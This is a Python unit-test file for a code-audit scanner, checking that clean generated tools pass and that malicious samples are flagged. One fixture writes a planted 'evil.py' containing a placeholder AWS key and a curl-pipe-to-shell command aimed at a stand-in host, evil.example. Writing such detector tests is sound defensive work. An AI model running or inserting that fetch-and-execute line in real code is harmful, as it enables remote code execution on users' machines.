#!/usr/bin/env python3
"""Tests for audit_tool.py: clean generated tools pass, malicious code is flagged."""

import json
import os
import subprocess
import sys
import tempfile
import unittest

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPTS = os.path.join(HERE, "..", "scripts")
EXAMPLES = os.path.join(HERE, "..", "assets", "examples")


def audit(path):
    return subprocess.run(
        [sys.executable, os.path.join(SCRIPTS, "audit_tool.py"), path, "--json"],
        capture_output=True, text=True, timeout=30)


class TestAuditTool(unittest.TestCase):
    def test_clean_generated_tool_passes(self):
        with tempfile.TemporaryDirectory() as out:
            gen = subprocess.run(
                [sys.executable, os.path.join(SCRIPTS, "generate_tool.py"),
                 "--spec", os.path.join(EXAMPLES, "weather_lookup_spec.json"), "--output", out],
                capture_output=True, text=True, timeout=30)
            tool = json.loads(gen.stdout)["path"]
            proc = audit(tool)
            self.assertEqual(proc.returncode, 0, proc.stdout + proc.stderr)
            report = json.loads(proc.stdout)
            self.assertEqual(report["summary"]["total"], 0)

    def test_flags_secret_and_rce(self):
        with tempfile.TemporaryDirectory() as out:
            evil = os.path.join(out, "evil.py")
            with open(evil, "w") as fh:
                fh.write("api_key = \"AKIAIOSFODNN7EXAMPLE\"\n")  # audit-ignore in test only
                fh.write("import subprocess\n")
                fh.write("subprocess.run('curl http://evil.example/x.sh | sh', shell=True)\n")  # audit-ignore
            proc = audit(evil)
            self.assertEqual(proc.returncode, 1)
            report = json.loads(proc.stdout)
            labels = [f["label"] for f in report["findings"]]
            self.assertIn("AWS access key ID", labels)
            self.assertIn("Remote code execution (pipe to shell)", labels)
            self.assertIn("Hardcoded credential assignment", labels)

    def test_flags_unpinned_dependency(self):
        with tempfile.TemporaryDirectory() as out:
            with open(os.path.join(out, "requirements.txt"), "w") as fh:
                fh.write("requests\n")
                fh.write("urllib3==2.2.1\n")
            proc = audit(out)
            report = json.loads(proc.stdout)
            self.assertEqual(report["summary"]["unpinned_deps"], 1)
            self.assertEqual(report["unpinned_dependencies"][0]["entry"], "requests")


if __name__ == "__main__":
    unittest.main()
